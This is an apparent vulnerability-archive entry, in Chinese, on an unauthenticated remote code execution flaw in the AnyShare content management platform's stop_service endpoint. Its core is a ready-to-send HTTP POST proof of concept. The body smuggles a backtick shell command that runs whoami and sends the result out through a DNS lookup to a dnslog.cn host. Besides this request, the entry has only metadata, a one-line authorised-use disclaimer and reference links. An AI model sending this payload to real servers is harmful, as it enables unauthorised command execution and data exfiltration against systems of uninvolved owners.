---
title: 爱数 AnyShare智能内容管理平台 stop_service 远程代码执行漏洞
cve: ''
severity: 高危
type: 远程代码执行
vendor: ''
product: AnyShare智能内容管理平台
published: '2025-09-10'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1965692584361857024
biupoc_url: https://poc.biu.life/ti/g0qcucnxR-ScXMgzL2nGLSH3eG-cOEhUcrtlinIh32tAoKi9Ka9bFF3iDfRSar8ffgr2GaW2YUls9Gmr-b5eWyM1tXJBFigXTqTwnE4wdgdu3dBt3u5-oLu_4osCTRXAXAmD6YQIIkQ
references:
- https://ddpoc.com/DVB-2025-10156.html
- https://cn-sec.com/archives/4475844.html
- https://cn-sec.com/archives/4320091.html
- https://zone.ci/secarticles/wx/503889.html
- https://www.gm7.org/archives/43433
- https://rivers.chaitin.cn/vuldb/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://github.com/Stone-One-1/AnyShare-POC
- https://www.cvedetails.com/cve/CVE-2025-34160/
- https://www.vulncheck.com/advisories/anyshare-serviceagent-api-unauthenticated-rce
- https://github.com/advisories/GHSA-77mc-w6j6-jgvg
---

# 爱数 AnyShare智能内容管理平台 stop_service 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g0qcucnxR-ScXMgzL2nGLSH3eG-cOEhUcrtlinIh32tAoKi9Ka9bFF3iDfRSar8ffgr2GaW2YUls9Gmr-b5eWyM1tXJBFigXTqTwnE4wdgdu3dBt3u5-oLu_4osCTRXAXAmD6YQIIkQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：远程代码执行
- **影响产品**：AnyShare智能内容管理平台
- **收录日期**：2025-09-10
- **PoC 状态**：Public

## 描述

爱数 AnyShare智能内容管理平台 stop_service 远程代码执行漏洞

## PoC

```http
POST /api/ServiceAgent/stop_service HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 36
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

["`ping `whoami`.74fe5m.dnslog.cn`"]
```

独立文件：[`pocs/2025/2025_爱数-anyshare智能内容管理平台-stop-service-远程代码执行漏洞.http`](../../pocs/2025/2025_爱数-anyshare智能内容管理平台-stop-service-远程代码执行漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1965692584361857024
- https://ddpoc.com/DVB-2025-10156.html
- https://cn-sec.com/archives/4475844.html
- https://cn-sec.com/archives/4320091.html
- https://zone.ci/secarticles/wx/503889.html
- https://www.gm7.org/archives/43433
- https://rivers.chaitin.cn/vuldb/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://github.com/Stone-One-1/AnyShare-POC
- https://www.cvedetails.com/cve/CVE-2025-34160/
- https://www.vulncheck.com/advisories/anyshare-serviceagent-api-unauthenticated-rce
- https://github.com/advisories/GHSA-77mc-w6j6-jgvg
